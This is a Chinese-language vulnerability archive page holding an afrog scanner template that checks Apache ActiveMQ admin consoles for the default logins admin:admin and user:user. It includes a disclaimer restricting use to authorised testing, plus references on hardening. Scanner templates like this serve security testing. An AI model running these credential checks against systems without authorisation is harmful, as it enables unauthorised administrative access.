---
title: 'activemq-default-password: ActiveMQ Default Password'
cve: ''
severity: 高危
type: ''
vendor: apache
product: ActiveMQ
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/activemq-default-password.yaml
biupoc_url: https://poc.biu.life/ti/xOA3BLO_11AeszJy_bq0Y6g0Wx7nHgUPeTP0TldEY-KjGPBxac_WihRLXXPm4-VhlwndiZSzMr_Ww4enqamJ
references:
- https://www.acunetix.com/vulnerabilities/web/apache-activemq-default-administrative-credentials/
- https://activemq.apache.org/components/classic/documentation/security
- https://activemq.apache.org/components/classic/documentation/getting-started
- https://activemq.apache.org/components/classic/documentation/encrypted-passwords
- https://github.com/chaitin/xray/blob/master/pocs/activemq-default-password.yml
- https://stackoverflow.com/questions/75058836/how-to-change-the-default-admin-password-in-activemq-artemis
- https://www.tenable.com/plugins/nessus/81375
- https://knowledge.informatica.com/s/article/533528?
- https://docs.expertflow.com/cx/4.6/change-default-activemq-passwords-using-configmap
- https://ggl-consulting.blogspot.com/2015/03/activemq-encrypt-activemq-console.html
---

# activemq-default-password: ActiveMQ Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xOA3BLO_11AeszJy_bq0Y6g0Wx7nHgUPeTP0TldEY-KjGPBxac_WihRLXXPm4-VhlwndiZSzMr_Ww4enqamJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ActiveMQ
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache ActiveMQ default login information was discovered.

## PoC

```yaml
id: activemq-default-password

info:
  name: ActiveMQ Default Password
  author: pa55w0rd
  severity: high
  verified: true
  description: |-
    Apache ActiveMQ default login information was discovered.
  reference:
    - https://knowledge.broadcom.com/external/article/142813/vulnerability-apache-activemq-admin-con.html
    - https://nvd.nist.gov/vuln/detail/CVE-2025-53833
  tags: apache,activemq,default-login
  created: 2023/06/17

set:
  admin: "base64('admin:admin')"
  user: "base64('user:user')"
rules:
  r0:
    request:
      method: GET
      path: /admin/
      headers:
        Authorization: Basic {{admin}}
    expression: |
      response.status == 200 && 
      response.body.ibcontains(b"Welcome to the Apache ActiveMQ Console of") && 
      response.body.bcontains(b"<h2>Broker</h2>")
  r1:
    request:
      method: GET
      path: /admin/
      headers:
        Authorization: Basic {{user}}
    expression: |
      response.status == 200 && 
      response.body.ibcontains(b"Welcome to the Apache ActiveMQ Console of") && 
      response.body.bcontains(b"<h2>Broker</h2>")
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_activemq-default-password-activemq-default-password.yaml`](../../pocs/2025/2025_activemq-default-password-activemq-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/activemq-default-password.yaml
- https://www.acunetix.com/vulnerabilities/web/apache-activemq-default-administrative-credentials/
- https://activemq.apache.org/components/classic/documentation/security
- https://activemq.apache.org/components/classic/documentation/getting-started
- https://activemq.apache.org/components/classic/documentation/encrypted-passwords
- https://github.com/chaitin/xray/blob/master/pocs/activemq-default-password.yml
- https://stackoverflow.com/questions/75058836/how-to-change-the-default-admin-password-in-activemq-artemis
- https://www.tenable.com/plugins/nessus/81375
- https://knowledge.informatica.com/s/article/533528?
- https://docs.expertflow.com/cx/4.6/change-default-activemq-passwords-using-configmap
- https://ggl-consulting.blogspot.com/2015/03/activemq-encrypt-activemq-console.html
